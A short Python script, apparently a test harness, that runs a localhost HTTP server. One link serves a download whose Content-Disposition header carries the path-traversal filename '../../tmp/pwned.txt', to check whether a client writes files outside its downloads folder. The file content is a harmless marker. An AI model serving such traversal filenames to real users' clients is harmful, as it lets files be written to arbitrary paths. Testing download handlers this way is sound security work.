# Serves a download whose filename tries to escape the downloads folder.
from http.server import BaseHTTPRequestHandler, HTTPServer

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/evil":
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", 'attachment; filename="../../tmp/pwned.txt"')
            self.end_headers()
            self.wfile.write(b"gotcha")
        else:
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(b'<a href="/evil">Get file</a>')
    def log_message(self, *a): pass

HTTPServer(("127.0.0.1", 8766), H).serve_forever()
